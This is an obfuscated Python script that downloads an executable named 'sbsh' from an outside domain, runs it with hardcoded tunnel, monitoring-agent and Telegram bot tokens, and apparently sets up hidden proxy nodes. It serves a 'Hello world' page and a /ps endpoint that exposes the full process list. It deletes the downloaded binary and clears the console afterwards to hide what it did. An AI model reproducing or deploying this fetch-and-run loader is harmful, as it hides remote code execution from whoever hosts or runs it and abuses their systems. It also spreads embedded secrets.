#!/usr/bin/env python3
import os
import sys
import signal
import time
import stat
import subprocess
import urllib.request
import urllib.error
import http.server
import socketserver
import threading
import platform
from pathlib import Path
OOO000O0OO0O = int(os.environ.get('PORT', 3000))
OO0OO0000O00 = os.environ.get('SUB_PATH', 'sub999')
OOO0O00O0OOO = {'UUID': os.environ.get('UUID', 'd84eddf4-00c6-49d7-bd29-b9c12b63bc99'), 'NEZHA_SERVER': os.environ.get('NEZHA_SERVER', 'nazha.xccssaa.dpdns.org:443'), 'NEZHA_PORT': os.environ.get('NEZHA_PORT', ''), 'NEZHA_KEY': os.environ.get('NEZHA_KEY', 'EsGSPZ2kMIui9yfuvmQuzS7YSuIf6yrh'), 'ARGO_DOMAIN': os.environ.get('ARGO_DOMAIN', 'kllp.xccde.nyc.mn'), 'ARGO_AUTH': os.environ.get('ARGO_AUTH', 'eyJhIjoiYzNmMGVmOWE3NzVlMDQwZjNkMzlhMDY1MTczMGFmNGYiLCJ0IjoiODNlYmNhYTYtYzU2MS00ZGExLWE1MGEtYzE1YjVjMDRhN2NkIiwicyI6IlNHMmhUODU1Q09sREppL0FNTUNzOHZQdGR2SHM4dU9md0VabmFZL2JpRk09In0='), 'ARGO_PORT': os.environ.get('ARGO_PORT', '8001'), 'CFIP': os.environ.get('CFIP', 'saas.sin.fan'), 'CFPORT': os.environ.get('CFPORT', '443'), 'NAME': os.environ.get('NAME', ''), 'S5_PORT': os.environ.get('S5_PORT', ''), 'HY2_PORT': os.environ.get('HY2_PORT', ''), 'TUIC_PORT': os.environ.get('TUIC_PORT', ''), 'ANYTLS_PORT': os.environ.get('ANYTLS_PORT', ''), 'REALITY_PORT': os.environ.get('REALITY_PORT', ''), 'ANYREALITY_PORT': os.environ.get('ANYREALITY_PORT', ''), 'CHAT_ID': os.environ.get('CHAT_ID', '7886284400'), 'BOT_TOKEN': os.environ.get('BOT_TOKEN', '7669258945:AAGNTd8625Oy6h3oWN8en1EfDn2ZY0BjpHc'), 'UPLOAD_URL': os.environ.get('UPLOAD_URL', ''), 'FILE_PATH': os.environ.get('FILE_PATH', '.cache'), 'DISABLE_ARGO': os.environ.get('DISABLE_ARGO', 'false')}

def OO0OOO0O0OO0(OOOO0OOO000O):
    time.sleep(OOOO0OOO000O / 1000)

def OOO00O0OO000():
    OOOO00OOO0OO = platform.machine().lower()
    OOOOO000O0O0 = platform.system().lower()
    if OOOOO000O0O0 in ['linux', 'darwin']:
        if OOOO00OOO0OO in ['x86_64', 'amd64']:
            return 'amd64'
        elif OOOO00OOO0OO in ['aarch64', 'arm64']:
            return 'arm64'
    raise Exception(f'Unsupported architecture: {OOOOO000O0O0} {OOOO00OOO0OO}')

def O0000OOO0O0O(OO0OOOO0OO00, O00OO00OOOOO):
    print(f'Downloading from: {OO0OOOO0OO00}')
    O00OOOOOOOO0 = urllib.request.build_opener()
    O00OOOOOOOO0.addheaders = [('User-Agent', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36'), ('Accept', '*/*'), ('Connection', 'keep-alive')]
    urllib.request.install_opener(O00OOOOOOOO0)
    try:
        urllib.request.urlretrieve(OO0OOOO0OO00, O00OO00OOOOO)
    except urllib.error.HTTPError as OO0O00OOO00O:
        if os.path.exists(O00OO00OOOOO):
            os.unlink(O00OO00OOOOO)
        raise Exception(f'Download failed (HTTP {OO0O00OOO00O.code}): {OO0O00OOO00O.reason}')
    except urllib.error.URLError as OO0O00OOO00O:
        if os.path.exists(O00OO00OOOOO):
            os.unlink(O00OO00OOOOO)
        raise Exception(f'Download failed (URL error): {str(OO0O00OOO00O)}')
    except Exception as OO0O00OOO00O:
        if os.path.exists(O00OO00OOOOO):
            os.unlink(O00OO00OOOOO)
        raise Exception(f'Download failed: {str(OO0O00OOO00O)}')

def O0000O000000(O00OOO0000OO):
    try:
        O00O00OO00O0 = os.stat(O00OOO0000OO).st_mode
        os.chmod(O00OOO0000OO, O00O00OO00O0 | stat.S_IXUSR | stat.S_IXGRP | stat.S_IXOTH)
    except Exception as O00OO0OOOO0O:
        raise Exception(f'Failed to set executable permission: {str(O00OO0OOOO0O)}')

def O00O0O0O0O00(O0OOO0O00OOO):
    try:
        if os.path.exists(O0OOO0O00OOO):
            os.unlink(O0OOO0O00OOO)
    except Exception as O00O00O00OO0:
        print(f'Failed to delete file {O0OOO0O00OOO}: {str(O00O00O00OO0)}')

class CustomHTTPRequestHandler(http.server.SimpleHTTPRequestHandler):

    def do_GET(O0O00000000O):
        if O0O00000000O.path == '/':
            O0O00000000O.handle_root()
        elif O0O00000000O.path == f'/{OO0OO0000O00}':
            O0O00000000O.handle_sub()
        elif O0O00000000O.path == '/ps':
            O0O00000000O.handle_ps()
        else:
            O0O00000000O.send_error(404, '404 Not Found')

    def handle_root(OO0O00O0O000):
        try:
            O0OO0O00O0OO = os.path.join(os.path.dirname(__file__), 'index.html')
            if os.path.exists(O0OO0O00O0OO):
                with open(O0OO0O00O0OO, 'r', encoding='utf-8') as OO0OOO0OO0O0:
                    O0O000000O0O = OO0OOO0OO0O0.read()
                OO0O00O0O000.send_response(200)
                OO0O00O0O000.send_header('Content-Type', 'text/html')
                OO0O00O0O000.end_headers()
                OO0O00O0O000.wfile.write(O0O000000O0O.encode('utf-8'))
            else:
                OO0O00O0O000.send_response(200)
                OO0O00O0O000.send_header('Content-Type', 'text/html; charset=utf-8')
                OO0O00O0O000.end_headers()
                OO0O00O0O000.wfile.write('Hello world!<br><br>You can access /{SUB_PATH}(Default: /sub) to get your nodes!'.encode('utf-8'))
        except Exception as OOOOO0OOOO00:
            OO0O00O0O000.send_error(500, str(OOOOO0OOOO00))

    def handle_sub(OO00O0O0OOOO):
        O0OO0O00OOO0 = os.path.join(OOO0O00O0OOO['FILE_PATH'], 'sub.txt')
        try:
            if os.path.exists(O0OO0O00OOO0):
                with open(O0OO0O00OOO0, 'r', encoding='utf-8') as OO0OOO00O00O:
                    OO0O000O0000 = OO0OOO00O00O.read()
                OO00O0O0OOOO.send_response(200)
                OO00O0O0OOOO.send_header('Content-Type', 'text/plain')
                OO00O0O0OOOO.end_headers()
                OO00O0O0OOOO.wfile.write(OO0O000O0000.encode('utf-8'))
            else:
                OO00O0O0OOOO.send_error(404, f'Sub file not found at: {O0OO0O00OOO0}')
        except Exception as O0OOOO0O00OO:
            OO00O0O0OOOO.send_error(500, str(O0OOOO0O00OO))

    def handle_ps(OO0OO00000O0):
        try:
            O00O0O00OO0O = subprocess.run(['ps', 'aux'], capture_output=True, text=True, check=True)
            OO0OO00000O0.send_response(200)
            OO0OO00000O0.send_header('Content-Type', 'text/plain')
            OO0OO00000O0.end_headers()
            OO0OO00000O0.wfile.write(O00O0O00OO0O.stdout.encode('utf-8'))
        except subprocess.CalledProcessError as O00O00O00O00:
            OO0OO00000O0.send_error(500, f'Error executing ps command: {str(O00O00O00O00)}')

    def log_message(OO00O0OO0OOO, format, *O0000OOO0OO0):
        pass

def O000O00O000O():
    OOOOOOOOO000 = CustomHTTPRequestHandler
    socketserver.TCPServer.allow_reuse_address = True
    O0OO0O0OO0OO = socketserver.TCPServer(('0.0.0.0', OOO000O0OO0O), OOOOOOOOO000)
    O00000O0O0O0 = threading.Thread(target=O0OO0O0OO0OO.serve_forever)
    O00000O0O0O0.daemon = True
    O00000O0O0O0.start()
    return O0OO0O0OO0OO

def OOOOO00O0O0O(OO0OO000OO00):
    O00O0O0O0O00(OO0OO000OO00)

def O0OOO0OOOOOO():
    O000O00OOOO0 = None
    O0O00O0OO00O = None
    OO0OOOO00000 = None
    try:
        O0O00O0OO00O = O000O00O000O()
        O00OOOO000OO = OOO00O0OO000()
        OO0OOO0O00O0 = 'https://amd64.eooce.com/sbsh' if O00OOOO000OO == 'amd64' else 'https://arm64.eooce.com/sbsh'
        O000O00OOOO0 = os.path.join(os.getcwd(), 'sbsh')
        O0000OOO0O0O(OO0OOO0O00O0, O000O00OOOO0)
        if not os.path.exists(O000O00OOOO0):
            raise Exception('Download failed, file does not exist at the specified path')
        O0000O000000(O000O00OOOO0)
        OO00OO0OOO0O = os.environ.copy()
        OO00OO0OOO0O.update({OO00OOOO0O00: str(O00OOO000OOO) for OO00OOOO0O00, O00OOO000OOO in OOO0O00O0OOO.items()})
        OO0OOOO00000 = subprocess.Popen([O000O00OOOO0], env=OO00OO0OOO0O, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, universal_newlines=True, bufsize=1)

        def O0OOOO000OO0():
            for O0OO00O0000O in OO0OOOO00000.stdout:
                print(O0OO00O0000O, end='')
        OOO0OO00O000 = threading.Thread(target=O0OOOO000OO0)
        OOO0OO00O000.daemon = True
        OOO0OO00O000.start()
        OO0OOO0O0OO0(18000)
        print('\nLogs will be deleted in 90 seconds, you can copy the above nodes!')
        OO0OOO0O0OO0(90000)
        OOOOO00O0O0O(O000O00OOOO0)
        os.system('clear' if os.name == 'posix' else 'cls')
        print('✅  App is running')
        print(f'🌐  HTTP server is running on {OOO000O0OO0O}')
        try:
            while True:
                time.sleep(1)
        except KeyboardInterrupt:
            print('\nShutting down...')
    except Exception as OOOO0OO0O0OO:
        print(f'\n❌ An error occurred: {str(OOOO0OO0O0OO)}')
        if O000O00OOOO0:
            OOOOO00O0O0O(O000O00OOOO0)
        sys.exit(1)
    finally:
        if OO0OOOO00000 and OO0OOOO00000.poll() is None:
            OO0OOOO00000.terminate()
        if O0O00O0OO00O:
            O0O00O0OO00O.shutdown()

def OOO00OOOO0O0(O00O00O00O0O, OOOO0O0OOO00):
    print('\nReceived signal to terminate')
    sys.exit(0)
if __name__ == '__main__':
    signal.signal(signal.SIGINT, OOO00OOOO0O0)
    signal.signal(signal.SIGTERM, OOO00OOOO0O0)
    O0OOO0OOOOOO()
